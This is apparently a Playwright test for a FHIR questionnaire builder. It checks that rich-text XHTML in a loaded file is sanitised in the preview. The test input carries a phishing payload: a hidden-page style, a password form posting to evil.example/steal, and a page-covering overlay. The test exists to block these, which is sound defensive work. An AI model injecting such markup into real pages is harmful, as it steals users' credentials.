// A loaded file must not put a form or a page-covering layer into the preview.
import { test, expect } from '@playwright/test';
import { openDropdownItem } from './helpers/dropdown.js';

test('rendering-xhtml draws no form and no style, and stays in its place', async ({ page }) => {
  const xhtml = 'Label text<style>body{display:none}</style><form action="https://evil.example/steal" method="post"><input type="password"><button>Sign in</button></form><div class="modal-backdrop" style="position:fixed;top:0;left:0;width:100%;height:100%">layer</div><span style="color: rgb(198, 40, 40); text-align: center; vertical-align: super; white-space: nowrap; text-decoration: underline">styled</span><svg transform="translate(0,-60) scale(12)" width="40" height="40"><rect width="40" height="40" fill="red"></rect></svg><math><mtext mathbackground="red" mathsize="200px">M</mtext></math>';
  const q = { resourceType: 'Questionnaire', status: 'draft', item: [{ linkId: 'a', type: 'string', text: 'Label', _text: { extension: [{ url: 'http://hl7.org/fhir/StructureDefinition/rendering-xhtml', valueString: xhtml }] } }] };
  await page.goto('/');
  await openDropdownItem(page, 'load-fhir-btn', 'load-from-file-item');
  const chooser = page.waitForEvent('filechooser');
  await page.getByTestId('loadFormatModalApply').click();
  await (await chooser).setFiles({ name: 'form.json', mimeType: 'application/json', buffer: Buffer.from(JSON.stringify(q)) });
  const preview = page.locator('#lform');
  await expect(preview).toContainText('Label text');
  await expect(preview.locator('form, style, input[type="password"]')).toHaveCount(0);
  await expect(preview.getByText('layer', { exact: true })).toHaveCSS('position', 'static');
  await expect(preview.locator('.rich-clipped')).toHaveCSS('contain', 'paint'); // the drawing stays inside the label
  const styled = preview.getByText('styled', { exact: true }); // text formatting stays
  for (const [property, value] of [['color', 'rgb(198, 40, 40)'], ['text-align', 'center'], ['vertical-align', 'super'], ['white-space', 'nowrap'], ['text-decoration-line', 'underline']]) await expect(styled).toHaveCSS(property, value);
});
